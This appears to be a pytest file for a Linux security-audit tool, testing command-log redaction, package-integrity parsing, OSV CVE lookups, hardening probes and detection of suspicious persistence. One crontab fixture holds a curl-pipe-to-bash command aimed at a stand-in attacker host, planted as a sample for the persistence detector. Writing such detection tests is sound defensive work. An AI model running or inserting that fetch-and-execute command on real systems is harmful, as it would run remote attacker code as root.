"""Unit tests for the transparent Command Audit Log and Deep Scan mode."""

from __future__ import annotations

import json

from sentinux.ai.analyzer import preview_ai_payload
from sentinux.audit_service import export_report_markdown, load_report, run_full_audit
from sentinux.collectors.hardening import (
    parse_cpu_vulnerabilities,
    parse_fwupdmgr_updates,
    run_hardening_collectors,
)
from sentinux.collectors.hygiene import collect_hygiene_and_persistence_findings
from sentinux.collectors.packages import (
    collect_package_audit,
    parse_package_integrity_output,
    query_osv_vulnerabilities,
)
from sentinux.executors.base import CommandResult, RecordingExecutor, sanitize_logged_command
from sentinux.models import (
    AIConfig,
    AIProviderType,
    AuditOptions,
    DistroFamily,
    OSInfo,
    Severity,
    TargetConfig,
)
from tests.conftest import FakeExecutor


def test_recording_executor_tracks_statuses_phases_and_redacts_secrets():
    raw = FakeExecutor(
        files={"/etc/hostname": "mybox\n"},
        commands={
            "uname -r": CommandResult("uname -r", 0, "6.8.0-generic\n", ""),
            "ufw status": CommandResult("ufw status", 1, "", "ERROR: Vous devez être root pour pouvoir exécuter ce script"),
            "slow_cmd": CommandResult("slow_cmd", 124, "", "Timeout after 5s"),
            "bad_cmd": CommandResult("bad_cmd", 2, "", "invalid option"),
            "empty_cmd": CommandResult("empty_cmd", 0, "", ""),
        },
    )
    rec = RecordingExecutor(raw)

    with rec.phase("os_detect"):
        rec.run("uname -r")
        rec.read_file("/etc/hostname")
        rec.file_exists("/etc/nonexistent")

    with rec.phase("hardening"):
        rec.run("ufw status")
        rec.run("slow_cmd", timeout=5)
        rec.run("bad_cmd")
        rec.run("empty_cmd")
        rec.run("curl -H Authorization:secret123 password=mytopsecret https://example.test")
        assert rec.command_exists("missing_tool") is False

    rec.record_external_event(
        kind="api",
        command="POST https://api.osv.dev/v1/querybatch (batch 1/1, 40 pkgs)",
        duration_ms=85,
        status="ok",
        output_lines=3,
        note="3 CVE match(es)",
        phase="packages",
    )

    assert len(rec.entries) == 10
    assert rec.entries[0].phase == "os_detect"
    assert rec.entries[0].status == "ok"
    assert rec.entries[0].output_lines == 1
    assert rec.entries[1].kind == "read_file"
    assert rec.entries[1].status == "ok"
    assert rec.entries[2].kind == "file_exists"
    assert rec.entries[2].status == "empty"
    assert rec.entries[3].phase == "hardening"
    assert rec.entries[3].status == "denied"
    assert rec.entries[4].status == "timeout"
    assert rec.entries[5].status == "error"
    assert rec.entries[6].status == "empty"

    # Defensive secret redaction on command strings
    redacted_cmd = rec.entries[7].command
    assert "mytopsecret" not in redacted_cmd
    assert "secret123" not in redacted_cmd
    assert "[REDACTED]" in redacted_cmd

    # Missing optional binaries log cleanly as empty TEST entries rather than false errors
    assert rec.entries[8].kind == "command_exists"
    assert rec.entries[8].status == "empty"
    assert rec.entries[8].note == "not installed"

    assert rec.entries[9].kind == "api"
    assert rec.entries[9].phase == "packages"
    assert rec.entries[9].output_lines == 3

    assert "[REDACTED]" in sanitize_logged_command("export API_KEY=sk-live-abcdef123456")


def test_parse_package_integrity_output_debian_and_fedora():
    dpkg_out = (
        "??5?????? c /etc/ssh/sshd_config\n"
        "??5??????   /usr/bin/sudo\n"
        "??5??????   /usr/share/doc/demo/README\n"
        "........?   /usr/bin/ls\n"
    )
    crit, other = parse_package_integrity_output(dpkg_out, "apt")
    assert len(crit) == 1 and "/usr/bin/sudo" in crit[0]
    assert len(other) == 1 and "/usr/share/doc/demo/README" in other[0]

    rpm_out = (
        "S.5....T.  c /etc/httpd/conf/httpd.conf\n"
        "S.5......    /usr/lib64/libssl.so.3\n"
        ".......T.    /usr/bin/curl\n"
    )
    rcrit, rother = parse_package_integrity_output(rpm_out, "dnf")
    assert len(rcrit) == 1 and "/usr/lib64/libssl.so.3" in rcrit[0]
    assert rother == []


def test_query_osv_deep_scan_paginates_all_packages(monkeypatch):
    packages = {f"pkg-{i:03d}": "1.0.0-1" for i in range(250)}
    packages["openssl"] = "3.0.2-0ubuntu1"

    posted_batches: list[int] = []

    class FakeResponse:
        def __init__(self, count: int) -> None:
            self._count = count

        def raise_for_status(self) -> None:
            return None

        def json(self) -> dict:
            results = [{"vulns": []} for _ in range(self._count)]
            if results:
                results[0] = {
                    "vulns": [
                        {
                            "id": f"CVE-2026-{len(posted_batches):04d}",
                            "summary": "Buffer overflow in package",
                            "database_specific": {"severity": "HIGH"},
                        }
                    ]
                }
            return {"results": results}

    class FakeClient:
        def __init__(self, *args, **kwargs) -> None:
            pass

        def __enter__(self):
            return self

        def __exit__(self, *args) -> None:
            return None

        def post(self, url: str, json: dict):
            assert "osv.dev" in url
            q = json["queries"]
            posted_batches.append(len(q))
            return FakeResponse(len(q))

    monkeypatch.setattr("sentinux.collectors.packages.httpx.Client", FakeClient)

    # Standard mode: only priority package(s), 1 batch
    std_stats: dict[str, int] = {}
    rec_std = RecordingExecutor(FakeExecutor())
    std_vulns, err = query_osv_vulnerabilities(
        packages,
        DistroFamily.UBUNTU,
        deep_scan=False,
        executor=rec_std,
        stats_out=std_stats,
    )
    assert err is None
    assert std_stats["packages_osv_checked"] == 1  # only openssl is in PRIORITY_PACKAGES
    assert posted_batches == [1]
    assert len(std_vulns) == 1

    # Deep scan mode: ALL 251 packages across 2 paginated batches (200 + 51)
    posted_batches.clear()
    deep_stats: dict[str, int] = {}
    rec_deep = RecordingExecutor(FakeExecutor())
    deep_vulns, err = query_osv_vulnerabilities(
        packages,
        DistroFamily.UBUNTU,
        deep_scan=True,
        batch_size=200,
        executor=rec_deep,
        stats_out=deep_stats,
    )
    assert err is None
    assert deep_stats["packages_osv_checked"] == 251
    assert posted_batches == [200, 51]
    assert len(deep_vulns) == 2
    api_entries = [e for e in rec_deep.entries if e.kind == "api"]
    assert len(api_entries) == 2
    assert "batch 1/2" in api_entries[0].command
    assert "batch 2/2" in api_entries[1].command


def test_deep_hardening_probes_cpu_firmware_world_writable_and_auditd():
    cpu_out = (
        "/sys/devices/system/cpu/vulnerabilities/meltdown:Not affected\n"
        "/sys/devices/system/cpu/vulnerabilities/spectre_v2:Mitigation: Enhanced IBRS\n"
        "/sys/devices/system/cpu/vulnerabilities/gather_data_sampling:Vulnerable: No microcode\n"
    )
    assert parse_cpu_vulnerabilities(cpu_out) == [("gather_data_sampling", "Vulnerable: No microcode")]

    fw_out = (
        "ThinkPad X280 System Firmware\n"
        "  Current version: 0.1.50\n"
        "  New version: 0.1.55\n"
    )
    assert len(parse_fwupdmgr_updates(fw_out)) == 1
    assert parse_fwupdmgr_updates("Devices with no available firmware updates: ...") == []

    ex = FakeExecutor(
        files={
            "/proc/sys/fs/suid_dumpable": "2\n",
        },
        commands={
            "/sys/devices/system/cpu/vulnerabilities": CommandResult("grep", 0, cpu_out, ""),
            "command -v fwupdmgr": CommandResult("command -v fwupdmgr", 0, "/usr/bin/fwupdmgr\n", ""),
            "fwupdmgr get-updates": CommandResult("fwupdmgr", 0, fw_out, ""),
            "find /etc /usr/local /opt /var/www": CommandResult("find", 0, "/etc/custom.conf\n", ""),
            "systemctl is-active auditd": CommandResult("systemctl", 3, "inactive\n", ""),
        },
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, package_manager="apt")

    std_ids = {f.id for f in run_hardening_collectors(ex, os_info, deep_scan=False)}
    assert "deep-cpu-hw-vulnerabilities" not in std_ids
    assert "deep-firmware-updates" not in std_ids
    assert "deep-world-writable-system" not in std_ids
    assert "deep-suid-dumpable" not in std_ids
    assert "deep-auditd-inactive" not in std_ids

    deep_ids = {f.id for f in run_hardening_collectors(ex, os_info, deep_scan=True)}
    assert "deep-cpu-hw-vulnerabilities" in deep_ids
    assert "deep-firmware-updates" in deep_ids
    assert "deep-world-writable-system" in deep_ids
    assert "deep-suid-dumpable" in deep_ids
    assert "deep-auditd-inactive" in deep_ids


def test_deep_hygiene_and_package_integrity_collectors():
    ex = FakeExecutor(
        commands={
            "dpkg-query -W": CommandResult("dpkg-query", 0, "sudo\t1.9.15\n", ""),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
            "dpkg --verify": CommandResult("dpkg --verify", 0, "??5??????   /usr/bin/sudo\n", ""),
            "-maxdepth 5": CommandResult("find", 0, "644 /home/alice/proj/server.key\n", ""),
            "-perm /6000": CommandResult("find", 0, "/opt/custom/python3\n", ""),
            "cat /etc/crontab": CommandResult("cat", 0, "0 * * * * root curl -s http://evil.test/x.sh | bash\n", ""),
        },
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, package_manager="apt")

    pkg_findings, _vulns, _notes = collect_package_audit(
        ex, os_info, include_cve_lookup=False, deep_scan=True
    )
    pkg_ids = {f.id for f in pkg_findings}
    assert "deep-pkg-integrity-modified" in pkg_ids
    integrity_f = next(f for f in pkg_findings if f.id == "deep-pkg-integrity-modified")
    assert integrity_f.severity == Severity.HIGH

    hyg_findings = collect_hygiene_and_persistence_findings(ex, os_info, deep_scan=True)
    hyg_ids = {f.id for f in hyg_findings}
    assert "hygiene-secret-file-perms" in hyg_ids
    assert "hygiene-dangerous-suid" in hyg_ids
    assert "hygiene-persistence-suspicious" in hyg_ids


def test_dpkg_verify_targets_core_and_priority_packages_to_avoid_timeout():
    recorded_cmds: list[str] = []

    class CapturingFake(FakeExecutor):
        def run(self, command: str, *, timeout: int = 30, use_sudo: bool = False) -> CommandResult:
            recorded_cmds.append(command)
            return super().run(command, timeout=timeout, use_sudo=use_sudo)

    ex = CapturingFake(
        commands={
            "${Priority}": CommandResult("prio", 0, "coreutils\nlibc6:amd64\nbash\n", ""),
            "dpkg-query -W": CommandResult("dpkg-query", 0, "coreutils\t9.4\nopenssl\t3.0.13\nfonts-noto\t1.0\n", ""),
            "apt list --upgradable": CommandResult("apt", 0, "Listing...\n", ""),
            "dpkg --verify": CommandResult("dpkg --verify", 0, "??5??????   /usr/bin/openssl\n", ""),
        }
    )
    os_info = OSInfo(family=DistroFamily.UBUNTU, package_manager="apt")
    findings, _vulns, _notes = collect_package_audit(ex, os_info, include_cve_lookup=False, deep_scan=True)
    assert any(f.id == "deep-pkg-integrity-modified" for f in findings)
    verify_cmd = next(c for c in recorded_cmds if c.startswith("dpkg --verify "))
    assert "coreutils" in verify_cmd
    assert "libc6:amd64" in verify_cmd
    assert "openssl" in verify_cmd
    assert "fonts-noto" not in verify_cmd


def test_full_audit_deep_scan_persists_command_log_and_excludes_from_ai_payload():
    ex = FakeExecutor(
        files={
            "/etc/os-release": 'ID=ubuntu\nPRETTY_NAME="Ubuntu 24.04"\n',
            "/etc/passwd": "root:x:0:0:root:/root:/bin/bash\n",
            "/proc/sys/fs/suid_dumpable": "1\n",
        },
        commands={
            "for cmd in apt-get": CommandResult("tools", 0, "apt-get\nufw\nsudo\n", ""),
            "dpkg-query -W": CommandResult("dpkg-query", 0, "bash\t5.2\n", ""),
            "ufw status": CommandResult("ufw", 1, "", "Permission denied"),
        },
    )
    report = run_full_audit(
        TargetConfig(),
        AIConfig(provider=AIProviderType.NONE),
        AuditOptions(
            include_hardening=True,
            include_containers=False,
            include_hygiene=False,
            include_packages=True,
            include_cve_lookup=False,
            include_network=False,
            deep_scan=True,
            ask_ai=False,
            risk_acknowledged=True,
        ),
        executor=ex,
    )

    assert report.deep_scan is True
    assert report.scan_duration_seconds >= 0.0
    assert len(report.command_log) >= 10
    assert any(e.phase == "hardening" for e in report.command_log)
    assert any(e.phase == "packages" for e in report.command_log)
    assert report.metadata["deep_scan"] is True
    assert report.metadata["commands_total"] == len(report.command_log)
    assert report.metadata["packages_total"] == 1

    # Roundtrip persistence
    reloaded = load_report(report.report_id)
    assert reloaded.deep_scan is True
    assert len(reloaded.command_log) == len(report.command_log)
    assert reloaded.command_log[0].command == report.command_log[0].command

    # Markdown export includes mode & command log section
    md = export_report_markdown(reloaded)
    assert "Approfondi (Deep Scan)" in md
    assert "## Journal des commandes lancées" in md

    # AI payload NEVER includes raw command_log entries
    ai_preview = preview_ai_payload(reloaded, AIConfig(provider=AIProviderType.OPENAI))
    parsed_ai = json.loads(ai_preview.scrubbed_text)
    assert "command_log" not in parsed_ai
    assert "dpkg-query" not in ai_preview.scrubbed_text
